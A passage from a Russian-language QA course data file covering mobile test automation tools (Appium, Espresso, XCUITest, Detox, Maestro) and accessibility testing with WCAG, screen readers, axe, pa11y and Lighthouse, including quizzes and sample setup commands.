                ],
                explanation: 'Smoke везде, регресс на эталонах, специфика на 1 устройстве — так вы не тратите время на 15 полных регрессов. Ротация за 4–6 релизов покрывает всю матрицу без единого «полного прогона на всех».',
              },
            },
          ],
        },
        {
          id: 'qa-l53',
          title: 'Автотесты: Appium и альтернативы',
          minutes: 30,
          steps: [
            {
              id: 'qa-l53-s1',
              title: 'Четыре подхода к автоматизации',
              type: 'theory',
              blocks: [
                { type: 'table', caption: 'Инструменты мобильной автоматизации', head: ['Инструмент', 'Платформа', 'Плюсы', 'Минусы'], rows: [['Appium', 'iOS + Android + Windows', 'Один код на обе платформы, любой язык', 'Медленнее нативных, требует настройки'], ['Espresso', 'Android', 'Быстрый, нативный, стабильный', 'Только Android, только Kotlin/Java'], ['XCUITest', 'iOS', 'Быстрый, нативный', 'Только iOS, только Swift/Objective-C'], ['Detox', 'React Native', 'Для RN-приложений, быстрый', 'Только React Native'], ['Maestro', 'iOS + Android', 'Очень простой YAML, для смоук-тестов', 'Меньше возможностей, молодой']] },
                { type: 'p', text: 'Appium — «мобильный Selenium»: один тест на Python/Java/JS работает и на iOS, и на Android. Это главный выбор, если у вас кроссплатформенная команда или хочется один фреймворк. Espresso и XCUITest — если нужна максимальная скорость и нативность (обычно их пишут сами разработчики).' },
                { type: 'note', text: 'В 2025 растёт Maestro: YAML-описание тестов, работает без компиляции, отлично для смоук-тестов и UI. Порог входа — минимальный. Для «проверить, что приложение открывается и логин работает» Maestro часто быстрее Appium. Но для сложных сценариев — Appium или нативные.' },
                {
                  type: 'p',
                  text: 'Все инструменты решают одну задачу — управлять приложением на устройстве, но делают это на разных уровнях. Appium работает снаружи: клиент по W3C WebDriver отправляет команды серверу Appium, тот через драйвер (UiAutomator2 на Android, XCUITest/WebDriverAgent на iOS) взаимодействует с устройством. Espresso работает внутри процесса приложения, XCUITest — в тестовом раннере через accessibility; оба быстрее и стабильнее Appium, потому что нет HTTP-прослойки, но привязаны к платформе и языку. Detox — серый ящик для React Native, Maestro — чёрный ящик с YAML без компиляции.',
                },
                {
                  type: 'table',
                  caption: 'Критерии выбора',
                  head: ['Инструмент', 'Скорость', 'Язык', 'Кроссплатформенность', 'Когда выбирать'],
                  rows: [
                    ['Appium', 'низкая–средняя', 'любой', 'iOS + Android', 'одна команда, оба стека, облака'],
                    ['Espresso', 'высокая', 'Kotlin/Java', 'только Android', 'нативные Android-тесты в CI'],
                    ['XCUITest', 'высокая', 'Swift/ObjC', 'только iOS', 'нативные iOS-тесты'],
                    ['Detox', 'высокая', 'JS/TS', 'только RN', 'React Native-приложение'],
                    ['Maestro', 'средняя', 'YAML', 'iOS + Android', 'быстрый смоук без кода'],
                  ],
                },
                {
                  type: 'mermaid',
                  caption: 'Как выбрать инструмент',
                  code: 'flowchart TD\n  A[Какое приложение?] -->|React Native| RN[Detox или Maestro]\n  A -->|нативное| B{Одна платформа?}\n  B -->|только Android| E[Espresso]\n  B -->|только iOS| X[XCUITest]\n  B -->|обе| C{Нужен смоук за день?}\n  C -->|да| M[Maestro]\n  C -->|нет| AP[Appium]',
                },
                {
                  type: 'note',
                  text: 'Выбор почти никогда не бывает «или-или». Типичная схема: нативные смоук-тесты у разработчиков, Appium — для сквозных пользовательских сценариев и матрицы устройств, Maestro — для быстрых проверок сборки. Главный критерий — не модность инструмента, а стоимость поддержки тестов в вашей команде.',
                },
              ],
            },
            {
              id: 'qa-l53-s2',
              title: 'Appium: основы',
              type: 'theory',
              blocks: [
                { type: 'code', lang: 'python', caption: 'Установка и первый тест', code: 'pip install Appium-Python-Client\nnpm install -g appium\nappium driver install uiautomator2      # Android\nappium driver install xcuitest          # iOS (только на Mac)\n\n# Запуск сервера Appium\nappium' },
                { type: 'code', lang: 'python', caption: 'Тест на Python', code: 'from appium import webdriver\nfrom appium.options.android import UiAutomator2Options\nfrom appium.webdriver.common.appiumby import AppiumBy\n\noptions = UiAutomator2Options()\noptions.platform_name = "Android"\noptions.device_name = "Pixel_7"\noptions.app = "/path/to/app.apk"\noptions.automation_name = "UiAutomator2"\n\ndriver = webdriver.Remote("http://localhost:4723", options=options)\n\n# Локаторы — по accessibility id, id, xpath\ndriver.find_element(AppiumBy.ID, "com.example.app:id/login").click()\ndriver.find_element(AppiumBy.ACCESSIBILITY_ID, "Email").send_keys("test@x.com")\n\ndriver.quit()' },
                { type: 'list', items: ['AppiumBy.ID — по resource-id (Android) или name (iOS)', 'AppiumBy.ACCESSIBILITY_ID — по accessibility label (лучший, кроссплатформенный)', 'AppiumBy.XPATH — медленный, хрупкий, но работает везде', 'Appium Inspector — визуальный инструмент для поиска локаторов (аналог DevTools)', 'driver.start_recording_screen() — запись видео для отладки'] },
                { type: 'note', text: 'Главная боль Appium — скорость: каждый шаг = HTTP-запрос к серверу Appium → команда → устройство. Один тест может идти 30–60 сек. Это медленнее Espresso в 5–10 раз. Поэтому в CI Appium-тесты обычно на smoke-уровне (5–20 сценариев), а не на полный регресс.' },
                {
                  type: 'p',
                  text: 'В Appium 2 возможности описываются W3C-совместимыми capabilities: стандартные platformName и browserName плюс специфичные для Appium с префиксом appium:. Для Android нужны appPackage и appActivity (или путь к APK), для iOS — bundleId. noReset сохраняет состояние между тестами, fullReset переустанавливает приложение; autoGrantPermissions автоматически выдаёт разрешения, что удобно для смоука, но скрывает баги отказа. Для параллельного запуска каждому UiAutomator2-сеансу нужен свой systemPort. Никаких sleep: только явные ожидания.',
                },
                {
                  type: 'table',
                  caption: 'Capabilities, которые ломают прогоны',
                  head: ['Capability', 'Смысл', 'Подводный камень'],
                  rows: [
                    ['appium:automationName', 'UiAutomator2 / XCUITest', 'несовпадение с платформой'],
                    ['appium:app', 'путь или URL к сборке', 'переустановка на каждом тесте'],
                    ['appium:appPackage / appActivity', 'запуск установленного Android-приложения', 'неверная activity — пустой экран'],
                    ['appium:noReset', 'не сбрасывать состояние', 'тесты зависят друг от друга'],
                    ['appium:autoGrantPermissions', 'выдать разрешения автоматически', 'скрывает сценарии отказа'],
                    ['appium:systemPort', 'порт UiAutomator2', 'конфликт при параллели'],
                    ['appium:newCommandTimeout', 'таймаут команды', 'долгие операции рвут сессию'],
                  ],
                },
                {
                  type: 'code',
                  caption: 'Наборы capabilities для двух платформ',
                  lang: 'yaml',
                  code: 'android:\n  platformName: Android\n  appium:automationName: UiAutomator2\n  appium:deviceName: Pixel_7\n  appium:app: /builds/app-debug.apk\n  appium:appPackage: com.example.app\n  appium:appActivity: .MainActivity\n  appium:noReset: false\n  appium:systemPort: 8201\n\niossim:\n  platformName: iOS\n  appium:automationName: XCUITest\n  appium:deviceName: iPhone 15\n  appium:bundleId: com.example.app\n  appium:noReset: true',
                },
                {
                  type: 'note',
                  text: 'Локаторы ищите через Appium Inspector и accessibility id — они переживают смену вёрстки и работают на обеих платформах. XPath оставьте как последний аргумент: он медленный и ломается от любого изменения дерева. И не полагайтесь на «магические» таймауты: если тест проходит только с sleep 5, значит, вы тестируете скорость эмулятора, а не приложение.',
                },
              ],
            },
            {
              id: 'qa-l53-s3',
              title: 'Что автоматизировать, а что нет',
              type: 'theory',
              blocks: [
                { type: 'p', text: 'Мобильная автоматизация хрупкая: эмуляторы долго стартуют, тесты падают из-за таймингов, разные устройства ломают локаторы. Есть смысл автоматизировать не всё подряд, а то, что даёт максимум пользы при минимуме хлопот.' },
                { type: 'list', items: ['✅ Smoke (логин, главный экран, ключевые действия) — на каждом релизе, на 2–3 устройствах', '✅ Критичные регрессии (оплата, заказ) — раз в сутки, на эталоне', '✅ Интеграционные сценарии (регистрация → покупка) — если долго и нудно руками', '❌ Проверка вёрстки на 20 моделях — визуальные тесты или ручная ротация', '❌ Специфика устройства (камера, биометрия, NFC) — ручной тест на реальном устройстве', '❌ Одноразовые проверки — не надо тратить время на автотест, если проверка нужна раз в квартал', '❌ Push-уведомления — сложно автоматизировать, обычно вручную'] },
                { type: 'note', text: 'Правило: если сценарий выполняется на каждом релизе и занимает > 2 минут руками — автоматизируйте. Если раз в квартал — ручной чек-лист проще и дешевле в поддержке. Мобильная автоматизация — самая дорогая в поддержке из всех видов.' },
                {
                  type: 'p',
                  text: 'Мобильная пирамида выглядит так же, как веб, но с поправкой на стоимость: модульные и компонентные тесты быстрые и дешёвые, API-тесты проверяют бизнес-логику без устройства, E2E-тесты дорогие и хрупкие, поэтому их должно быть мало. Автоматизируйте то, что выполняется часто, занимает время и стабильно; оставьте руками редкие, «глазастые» и железячные проверки. Основные источники флаки: анимации, сеть, время, медленные устройства и общие тестовые данные.',
                },
                {
                  type: 'table',
                  caption: 'Уровни и их место',
                  head: ['Уровень', 'Доля', 'Время', 'Где запускать'],
                  rows: [
                    ['Unit / component', 'много', 'секунды', 'у разработчика, PR'],
                    ['API / integration', 'средне', 'минуты', 'PR и nightly'],
                    ['E2E UI (Appium)', 'мало', '10–40 минут', 'nightly, перед релизом'],
                    ['Смоук на устройствах', 'единицы', '5–10 минут', 'каждый билд, ферма'],
                    ['Ручные исследования', 'по потребности', 'часы', 'реальные устройства'],
                  ],
                },
                {
                  type: 'code',
                  caption: 'Стабилизация окружения автотестов',
                  lang: 'bash',
                  code: 'adb shell settings put global window_animation_scale 0\nadb shell settings put global transition_animation_scale 0\nadb shell settings put global animator_duration_scale 0\n\npytest -m smoke -n 4 --dist loadscope --alluredir=allure-results\npytest -m \'not flaky\' --reruns 1 --reruns-delay 2',
                },
                {
                  type: 'note',
                  text: 'Ретраи лечат симптом, а не причину. Правило: тест, упавший в ретрае, попадает в карантин и разбирается в течение недели; если причину не нашли — тест удаляют или переписывают, но не оставляют «вечно зелёным» с тремя попытками. Иначе через месяц половина прогона — это шум, которому никто не верит.',
                },
              ],
            },
            {
              id: 'qa-l53-s4',
              title: 'Проверь себя',
              type: 'quiz',
              quiz: {
                kind: 'single',
                question: 'Какой инструмент выбрать для кроссплатформенной автоматизации на Python (iOS + Android)?',
                options: [
                  { id: 'a', text: 'Espresso' },
                  { id: 'b', text: 'XCUITest' },
                  { id: 'c', text: 'Appium' },
                  { id: 'd', text: 'Detox' },
                ],
                correct: ['c'],
                explanation: 'Appium — единственный в списке, который работает и на iOS, и на Android, и поддерживает Python. Espresso — только Android/Kotlin, XCUITest — только iOS/Swift, Detox — только React Native.',
              },
            },
            {
              id: 'qa-l53-s5',
              title: 'Проверь себя: выбор инструмента',
              type: 'quiz',
              quiz: {
                kind: 'matching',
                question: 'Сопоставьте ситуацию и оптимальный инструмент',
                pairs: [
                  { left: 'Команда пишет на Swift, только iOS', right: 'XCUITest' },
                  { left: 'Команда на Kotlin, только Android', right: 'Espresso' },
                  { left: 'Python-команда, iOS + Android', right: 'Appium' },
                  { left: 'React Native-приложение', right: 'Detox' },
                ],
                explanation: 'Swift + iOS → XCUITest. Kotlin + Android → Espresso. Python + обе платформы → Appium. React Native → Detox. На собеседовании mobile QA: «какой инструмент выбрали бы для X?» — это ответ.',
              },
            },
          ],
        },
      ],
    },

    // ─────────────────────────────────────────────
    // m8 — Accessibility (было qa-m13)
    // ─────────────────────────────────────────────
    {
      id: 'qa-a-m8',
      title: 'Accessibility (a11y)',
      lessons: [
        {
          id: 'qa-l54',
          title: 'Что такое a11y и зачем она нужна',
          minutes: 20,
          steps: [
            {
              id: 'qa-l54-s1',
              title: 'Доступность для всех',
              type: 'theory',
              blocks: [
                { type: 'p', text: 'Accessibility (a11y — от англ. accessibility, где 11 букв между a и y) — это практика создания продуктов, которыми могут пользоваться люди с ограниченными возможностями. Это не только про слепых (скринридеры), но и про людей с моторными нарушениями (навигация только клавиатурой), когнитивными особенностями, временными травмами (сломанная рука) и даже про ситуативные ограничения (яркое солнце на экране, нет звука в метро).' },
                { type: 'p', text: 'Стандарт **WCAG** (Web Content Accessibility Guidelines) описывает, как делать доступные интерфейсы. Уровни: A (минимум), AA (стандарт для большинства стран/законов), AAA (максимум).' },
                { type: 'list', items: ['A — базовый уровень (есть alt-тексты, работает клавиатура)', 'AA — обязательный по закону во многих странах (контраст 4.5:1, субтитры)', 'AAA — экспертный уровень (контраст 7:1, язык жестов)'] },
                { type: 'note', text: 'Принципы POUR: Perceivable (воспринимаемо), Operable (управляемо), Understandable (понятно), Robust (надёжно — работает со скринридерами). На собеседовании QA вопрос «что такое a11y» и «какие принципы» — частый.' },
                {
                  type: 'p',
                  text: 'WCAG 2.2 — это 4 принципа, 13 руководств и 86 критериев успеха (78 из WCAG 2.1 минус устаревший 4.1.1 Parsing плюс 9 новых). Каждый критерий имеет уровень A, AA или AAA. Новые критерии 2.2 стоит знать: 2.4.11 Focus Not Obscured (фокус не скрыт липкими панелями), 2.5.7 Dragging Movements (действие доступно без перетаскивания), 2.5.8 Target Size Minimum (24×24 CSS px), 3.2.6 Consistent Help (помощь в одном месте), 3.3.7 Redundant Entry (не заставляйте вводить одно и то же дважды), 3.3.8 Accessible Authentication (не требуйте капчу и пароль без альтернативы).',
                },
                {
                  type: 'table',
                  caption: 'POUR: принцип, смысл и типичный баг',
                  head: ['Принцип', 'Смысл', 'Пример критерия', 'Типичный баг'],
                  rows: [
                    ['Perceivable', 'можно воспринять', '1.1.1 Alt, 1.4.3 Contrast', 'картинка без alt, серый текст'],
                    ['Operable', 'можно управлять', '2.1.1 Keyboard, 2.4.7 Focus Visible', 'клик только мышью, невидимый фокус'],
                    ['Understandable', 'понятно', '3.3.1 Error Identification', 'ошибка без указания поля'],
                    ['Robust', 'работает с assistive tech', '4.1.2 Name, Role, Value', 'кнопка без имени, битый ARIA'],
                  ],
                },
                {
                  type: 'p',
                  text: 'Юридический контекст: European Accessibility Act применяется с 28 июня 2025 года к широкому кругу цифровых продуктов; в США иски по ADA — обычная практика; EN 301 549 и Section 508 задают требования для госсектора; в России действует ГОСТ Р 52872-2019. Бизнес-аргументы не менее важны: доступность улучшает SEO, снижает поддержку, расширяет аудиторию и защищает от репутационных рисков. Для тестировщика это означает, что a11y-баг — не «пожелание», а дефект с юридическими последствиями.',
                },
                {
                  type: 'note',
                  text: 'Доступность нужна не только «слепым пользователям». Сломанная рука, яркое солнце, шум в метро, старая модель телефона, временная потеря зрения после капель — это те же ограничения. Поэтому a11y-проверки заодно ловят проблемы с клавиатурой, масштабом и контрастом, которые раздражают всех.',
                },
              ],
            },
            {
              id: 'qa-l54-s2',
              title: 'Что проверять в первую очередь',
              type: 'theory',
              blocks: [
                { type: 'list', items: ['Клавиатура: можно ли пройти весь сценарий без мыши? Виден ли фокус (outline)?', 'Семантика: используются ли правильные теги (button вместо div onClick, label для input)?', 'Изображения: есть ли alt-текст? Декоративные картинки — alt=""?', 'Контраст: читается ли текст на фоне? (минимум 4.5:1 для текста)', 'Формы: связаны ли ошибки с полями? Понятны ли сообщения?', 'Видео: есть ли субтитры и расшифровка?'] },
                { type: 'note', text: 'Самый быстрый тест: отключите мышь и попробуйте пройти сценарий только с Tab/Enter/Space. Если не получается — это a11y-баг. Следующий шаг — включить скринридер (NVDA на Windows, VoiceOver на Mac).' },
                {
                  type: 'p',
                  text: 'Начинайте с клавиатуры. Tab должен проходить по логическому порядку, фокус — быть видимым (контраст не ниже 3:1 к фону), модальное окно — удерживать фокус и возвращать его на кнопку-триггер после закрытия, а Esc — закрывать. Дальше семантика: button вместо div с onClick, label у каждого поля, один h1 и без пропусков уровней, landmarks (main, nav, header, footer). Ошибки формы должны быть связаны с полем через aria-describedby и announced, а не просто нарисованы красным.',
                },
                {
                  type: 'table',
                  caption: 'Быстрые проверки и их критерии',
                  head: ['Проверка', 'Критерий', 'Как проверить'],
                  rows: [
                    ['Фокус виден', '2.4.7', 'Tab по странице, смотреть на обводку'],
                    ['Порядок фокуса', '2.4.3', 'Tab и следить за перемещением'],
                    ['Нет ловушек', '2.1.2', 'попробовать выйти из модалки и виджета'],
                    ['Alt у изображений', '1.1.1', 'отключить картинки, прочитать текст'],
                    ['Контраст текста', '1.4.3', 'axe DevTools или контраст-чекер'],
                    ['Масштаб 200%', '1.4.4', 'зум браузера, проверить вёрстку'],
                    ['Reflow 320px', '1.4.10', 'ширина 320 CSS px без горизонтального скролла'],
                    ['Размер цели', '2.5.8', '24×24 CSS px минимум для интерактивных элементов'],
                  ],
                },
                {
                  type: 'code',
                  caption: 'Сценарий «только клавиатура» за 10 минут',
                  lang: 'text',
                  code: '1. Открыть страницу, нажать Tab — появился ли фокус, виден ли он.\n2. Пройти до конца формы: все поля и кнопки доступны?\n3. Открыть модальное окно: фокус внутри? Tab не уходит на фон?\n4. Закрыть по Esc: фокус вернулся на кнопку открытия?\n5. Отправить форму с ошибкой: фокус на ошибке? Ошибка озвучена?\n6. Пройти сценарий до конца без мыши. Если застряли — баг с критерием 2.1.1/2.1.2.',
                },
                {
                  type: 'note',
                  text: 'Десять минут клавиатурного прохода находят больше, чем час чтения WCAG. Записывайте, где именно потерялся фокус: «после третьего поля Tab уходит в подвал» — воспроизводимый баг, «клавиатура не работает» — нет. Для каждого бага указывайте критерий WCAG: это ускоряет триаж и показывает уровень экспертизы.',
                },
              ],
            },
            {
              id: 'qa-l54-s3',
              title: 'Проверь себя',
              type: 'quiz',
              quiz: {
                kind: 'single',
                question: 'Какой уровень WCAG обычно требуется по закону (например, в ЕС и США)?',
                options: [
                  { id: 'a', text: 'Уровень A' },
                  { id: 'b', text: 'Уровень AA' },
                  { id: 'c', text: 'Уровень AAA' },
                  { id: 'd', text: 'Любой на выбор' },
                ],
                correct: ['b'],
                explanation: 'AA — стандарт для законодательства (ADA в США, European Accessibility Act). A — недостаточно (только база). AAA — слишком строго для массового внедрения (контраст 7:1, язык жестов).',
              },
            },
            {
              id: 'qa-l54-s4',
              title: 'Как проверять a11y на практике',
              type: 'theory',
              blocks: [
                { type: 'p', text: 'Проверять a11y — не «прочитать WCAG и согласиться». Это конкретные действия, которые можно выполнить за 15 минут на любой странице.' },
                { type: 'list', items: ['Отключите мышь. Пройдите весь сценарий только Tab / Enter / Space. Если не получается — баг.', 'Включите скринридер (NVDA / VoiceOver). Закройте глаза. Попробуйте пройти сценарий на слух.', 'Увеличьте масштаб до 200%. Вёрстка не должна разваливаться.', 'Включите high contrast mode (Windows) — текст не должен исчезнуть.', 'Отключите изображения в браузере. Alt-тексты должны читаться.', 'Проверьте контраст через axe DevTools — красный текст на розовом фоне, скорее всего, не пройдёт AA.'] },
                { type: 'note', text: '15 минут на страницу: Tab-навигация + скринридер + axe DevTools. Это ловит 60–70% проблем. Полный аудит — отдельная задача, но 80% багов находятся на этом минимуме.' },
                {
                  type: 'p',
                  text: 'Практический аудит идёт слоями. Сначала автоматический скан (axe DevTools, Lighthouse) — он быстро снимает очевидное: alt, контраст, подписи, ARIA. Потом ручной проход клавиатурой. Потом скринридер: включите NVDA или VoiceOver и пройдите сценарий на слух, отмечая, что именно произносится и в каком порядке. Затем масштаб 200–400%, высокий контраст, reduced motion, проверка на мобильном со скринридером. В конце — когнитивная проверка: понятны ли сообщения, нет ли таймеров без предупреждения.',
                },
                {
                  type: 'table',
                  caption: 'Слой проверки и его пределы',
                  head: ['Шаг', 'Инструмент', 'Что ловит', 'Что не ловит'],
                  rows: [
                    ['Автоскан', 'axe, Lighthouse, pa11y', 'контраст, alt, labels, ARIA', 'смысл alt, порядок фокуса'],
                    ['Клавиатура', 'Tab/Shift+Tab/Esc', 'ловушки, невидимый фокус', 'качество озвучки'],
                    ['Скринридер', 'NVDA, VoiceOver, TalkBack', 'имена, роли, live regions', 'визуальную вёрстку'],
                    ['Масштаб', 'зум, 320px, text spacing', 'reflow, обрезку текста', 'логику взаимодействия'],
                    ['Когнитивный', 'экспертная оценка', 'сложные формулировки, таймеры', 'технические атрибуты'],
                  ],
                },
                {
                  type: 'code',
                  caption: 'Автоматический слой из командной строки',
                  lang: 'bash',
                  code: 'npx @axe-core/cli https://staging.example.com --tags wcag2a,wcag2aa,wcag21aa,wcag22aa\nnpx pa11y https://staging.example.com --standard WCAG2AA --reporter json > pa11y.json\nnpx lighthouse https://staging.example.com --only-categories=accessibility --output=json --output-path=lh.json --chrome-flags=\'--headless=new\'',
                },
                {
                  type: 'note',
                  text: 'Автоматика даёт ложные срабатывания и пропуски: «incomplete» в axe — это не «ок», а «нужен человек». И наоборот, зелёный отчёт не означает доступность: скринридер может читать «button» без имени при формально валидном HTML. Финальное решение всегда за ручной проверкой, а лучший тест — пользователь с assistive technology.',
                },
              ],
            },
            {
              id: 'qa-l54-s5',
              title: 'Проверь себя: POUR',
              type: 'quiz',
              quiz: {
                kind: 'matching',
                question: 'Сопоставьте принцип POUR и пример проверки',
                pairs: [
                  { left: 'Perceivable (воспринимаемо)', right: 'У изображения есть alt-текст' },
                  { left: 'Operable (управляемо)', right: 'Сценарий проходится только с клавиатуры' },
                  { left: 'Understandable (понятно)', right: 'Сообщения об ошибках объясняют, как исправить' },
                  { left: 'Robust (надёжно)', right: 'Работает со скринридером NVDA / VoiceOver' },
                ],
                explanation: 'POUR — четыре принципа WCAG. Perceivable — можно воспринять (alt). Operable — можно управлять (клавиатура). Understandable — понятно (ошибки). Robust — работает с assistive tech. На собеседовании senior QA: «что такое POUR?» — четыре из этого списка.',
              },
            },
          ],
        },
        {
          id: 'qa-l55',
          title: 'Инструменты a11y-тестирования',
          minutes: 25,
          steps: [
            {
              id: 'qa-l55-s1',
              title: 'Автоматические инструменты',
              type: 'theory',
              blocks: [
                { type: 'p', text: 'Автоматика находит около 30–40% проблем (контраст, alt, aria-атрибуты). Остальное — ручной тест со скринридером.' },
                { type: 'list', items: ['Lighthouse (вкладка в Chrome DevTools) — общий аудит, есть блок Accessibility', 'axe DevTools (расширение для Chrome) — самый мощный автоматический сканер', 'WAVE (расширение) — визуализация проблем прямо на странице', 'Playwright + axe-core — интеграция в автотесты (@axe-core/playwright)'] },
                { type: 'note', text: 'Для CI/CD: @axe-core/playwright или pa11y — запускают a11y-проверку на каждом PR. Падение a11y-теста = блокировка мержа (если настроить).' },
                {
                  type: 'p',
                  text: 'Автоматика проверяет то, что можно вычислить по DOM и стилям: наличие alt, контраст, подписи полей, валидность ARIA, дубли id, lang, порядок заголовков, текст ссылок, иногда размер целей. Она не проверяет смысл: alt «image1» формально есть, но бесполезен; фокус технически виден, но перекрыт липкой панелью; скринридер произносит «кнопка» без имени, потому что aria-label пустой. Поэтому автотест — фильтр дешёвых ошибок, а не замена аудиту.',
                },
                {
                  type: 'table',
                  caption: 'Инструменты и их роль',
                  head: ['Инструмент', 'Тип', 'Сильные стороны', 'Ограничения'],
                  rows: [
                    ['axe-core / axe DevTools', 'движок правил', 'точные правила, impact, CI', 'не проверяет смысл и порядок'],
                    ['Lighthouse', 'аудит страницы', 'общий обзор, метрики', 'один прогон, шумная оценка'],
                    ['pa11y / pa11y-ci', 'CLI для CI', 'простой порог по числу ошибок', 'меньше правил, чем у axe'],
                    ['WAVE', 'визуализация', 'наглядно для дизайнеров', 'ручной просмотр'],
                    ['Accessibility Insights', 'Fast Pass', 'пошаговый сценарий', 'ориентирован на Windows и Edge'],
                  ],
                },
                {
                  type: 'code',
                  caption: 'pa11y-ci: конфиг и запуск',
                  lang: 'bash',
                  code: '# .pa11yci\n# {"defaults": {"standard": "WCAG2AA", "timeout": 30000},\n#  "urls": ["https://staging.example.com/", "https://staging.example.com/cart"]}\nnpx pa11y-ci --config .pa11yci\nnpx pa11y-ci --json > pa11y-ci.json\n\n# порог: падать, если ошибок больше нуля\nnpx pa11y-ci --config .pa11yci --threshold 0',
                },
                {
                  type: 'note',
                  text: 'Не гонитесь за 100 баллами Lighthouse: оценка зависит от набора проверок, версии и запуска, а высокий балл не гарантирует доступность. Гораздо полезнее зафиксировать базовый уровень: ноль critical/serious нарушений на ключевых страницах и отсутствие роста по сравнению с прошлым прогоном. Тогда регресс виден, а команда не спорит о процентах.',
                },
              ],
            },
            {
              id: 'qa-l55-s2',
              title: 'Скринридеры',
              type: 'theory',
              blocks: [
                { type: 'code', lang: 'text', caption: 'Чем тестировать', code: 'NVDA (Windows) — бесплатный, самый популярный\nJAWS (Windows) — платный, корпоративный стандарт\nVoiceOver (macOS/iOS) — встроен, Command+F5\nTalkBack (Android) — встроен\nNarrator (Windows) — встроен, но менее популярен' },
                { type: 'p', text: 'Начинать лучше с NVDA (Windows) или VoiceOver (Mac). Включите, закройте глаза (или монитор) и попробуйте пройти сценарий на слух. Если не получается — это баг.' },
                { type: 'note', text: 'Частые баги: кнопка без имени (скринридер читает «button»), изображение без alt (читает «image» или путь к файлу), модальное окно без focus trap (Tab уходит за его пределы).' },
                {
                  type: 'p',
                  text: 'Скринридер читает не HTML, а дерево доступности: имя, роль, значение, состояние. Поэтому div с onClick может выглядеть кнопкой, но озвучиваться как текст; aria-label перекрывает видимый текст и ломает поиск по странице; aria-hidden на фокусируемом элементе делает его невидимым для скринридера, но оставляет в Tab-порядке — классическая ловушка. В режиме browse (NVDA) стрелки читают страницу, в focus-режиме — управляют элементом; переключение Insert+Space. VoiceOver использует ротор (VO+U) для навигации по заголовкам, ссылкам, формам и ориентирам.',
                },
                {
                  type: 'table',
                  caption: 'Скринридеры и базовые команды',
                  head: ['Скринридер', 'Платформа', 'Что нажать', 'Навигация'],
                  rows: [
                    ['NVDA', 'Windows', 'Ctrl+Alt+N', 'H заголовки, D ориентиры, K ссылки, F поля'],
                    ['JAWS', 'Windows', 'запуск из меню', 'H, R, F, Insert+F7'],
                    ['VoiceOver', 'macOS', 'Cmd+F5', 'VO+U ротор, VO+→ следующий'],
                    ['VoiceOver', 'iOS', 'Настройки → Универсальный доступ', 'свайп вправо/влево, двойной тап'],
                    ['TalkBack', 'Android', 'Настройки → Спец. возможности', 'свайп вправо/влево, двойной тап'],
                  ],
                },
                {
                  type: 'code',
                  caption: 'Что слушать при проверке',
                  lang: 'text',
                  code: '1. Имя и роль: «Кнопка Оформить заказ», а не «Кнопка» или «div».\n2. Состояние: «флажок установлен», «поле обязательно», «свёрнуто».\n3. Порядок: чтение совпадает с визуальным и логическим порядком.\n4. Ошибки: после отправки скринридер сообщает текст ошибки и к какому полю она относится.\n5. Динамика: toast и счётчик озвучиваются через live region, а не молча меняются.\n6. Модалка: фокус внутри, фон не читается, Esc закрывает, фокус возвращается.',
                },
                {
                  type: 'note',
                  text: 'Одного скринридера достаточно для старта: NVDA бесплатен, VoiceOver встроен. Не тестируйте «вообще все» — выберите пару «браузер + скринридер», которая есть у реальных пользователей, и проходите ключевые сценарии. Озвучку записывайте на видео: разработчику проще услышать баг, чем поверить на слово.',
                },
              ],
            },
            {
              id: 'qa-l55-s3',
              title: 'Проверь себя',
              type: 'quiz',
              quiz: {
                kind: 'multiple',
                question: 'Какие инструменты помогают проверять доступность?',
                options: [
                  { id: 'a', text: 'Lighthouse' },
                  { id: 'b', text: 'axe DevTools' },
                  { id: 'c', text: 'Postman' },
                  { id: 'd', text: 'Скринридер (NVDA)' },
                ],
                correct: ['a', 'b', 'd'],
                explanation: 'Lighthouse и axe — автоматические сканеры. Скринридер — ручная проверка. Postman — для API-тестов (к a11y отношения не имеет).',
              },
            },
            {
              id: 'qa-l55-s4',
              title: 'Проверь себя: инструменты',
              type: 'quiz',
              quiz: {
                kind: 'matching',
                question: 'Сопоставьте инструмент и его роль',
                pairs: [
                  { left: 'Lighthouse', right: 'Общий аудит и метрики' },
                  { left: 'axe DevTools', right: 'Автоматический поиск a11y-ошибок' },
                  { left: 'NVDA', right: 'Скринридер для ручного теста' },
                  { left: '@axe-core/playwright', right: 'a11y-проверка в автотестах' },
                ],
                explanation: 'Lighthouse — общий аудит. axe — точечный поиск ошибок. NVDA — «глаза» для скринридера. axe-core в Playwright — автоматизация a11y в CI.',
              },
            },
            {
              id: 'qa-l55-s5',
              title: 'a11y в CI: Playwright + axe-core',
              type: 'theory',
              blocks: [
                { type: 'p', text: 'Ручная проверка a11y на каждом PR — не реально. Решение — автоматическая проверка в CI через @axe-core/playwright: тот же движок, что в расширении, но в автотестах.' },
                { type: 'code', lang: 'python', caption: 'pytest + playwright + axe (через JS-injection)', code: 'from playwright.sync_api import Page\n\ndef test_a11y_homepage(page: Page):\n    page.goto("/")\n    # инжектим axe-core и запускаем аудит\n    page.add_script_tag(url="https://cdnjs.cloudflare.com/ajax/libs/axe-core/4.10.0/axe.min.js")\n    result = page.evaluate("axe.run()")\n    violations = result["violations"]\n    assert violations == [], [\n        f"{v[\'id\']}: {v[\'description\']}" for v in violations\n    ]' },
                { type: 'list', items: ['axe-core — движок внутри расширения и автотестов (одинаковые правила)', 'В CI — 3–5 ключевых страниц с axe, не весь сайт (быстро)', 'Автоматика ловит 30–40% проблем (контраст, alt, ARIA)', 'Остальное — ручной тест (Tab-навигация, скринридер)', 'Падение a11y-теста = блокировка мержа (если настроено)'] },
                { type: 'note', text: 'На собеседовании senior QA: «как встроить a11y в CI?» — «Playwright + axe-core на ключевых страницах, падение при critical/high. Ручной аудит — раз в спринт». Ответ «только вручную» — устарел.' },
                {
                  type: 'p',
                  text: 'В CI axe-core подключают локально, а не с CDN: сборка не должна зависеть от интернета и версии по ссылке. Установите пакет axe-core, читайте axe.min.js из node_modules и инжектируйте в страницу. Запускайте с ограничением по тегам (wcag2a, wcag2aa, wcag21aa, wcag22aa), фильтруйте по impact — падать только на critical и serious, иначе команда утонет в мелочах. Результат прикрепляйте к Allure: id правила, impact, help, селекторы узлов.',
                },
                {
                  type: 'code',
                  caption: 'Локальный axe-core и строгий порог',
                  lang: 'python',
